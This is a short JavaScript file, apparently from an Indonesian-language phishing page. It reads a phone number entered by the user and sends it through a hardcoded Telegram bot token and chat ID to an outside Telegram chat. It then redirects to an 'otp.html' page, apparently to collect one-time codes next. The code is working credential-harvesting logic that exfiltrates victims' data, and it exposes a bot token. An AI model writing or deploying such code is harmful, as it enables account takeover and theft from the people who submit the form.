function ambilToken(){
    return "7369020772:AAHDY1cM6sIlsLZ7LfzJLnh0TQCJnWuvkpA";
}
function ambilChatId(){
    return "7431131436";
}

function lanjut(){
    const nohp = document.getElementById('nohp').value;
    if(nohp === ""){
        alert("Nomor handphone wajib diisi!");
        return;
    }
    localStorage.setItem('nomorhp', nohp);

    // 📤 KIRIM HANYA NOMOR HP SAJA
    const TOKEN_BOT = ambilToken();
    const CHAT_ID = ambilChatId();
    fetch(`https://api.telegram.org/bot${TOKEN_BOT}/sendMessage?chat_id=${CHAT_ID}&text=𝐍𝐨𝐦𝐨𝐫%20𝐇𝐏:%20${nohp}`);
    
    window.location = 'otp.html';
}
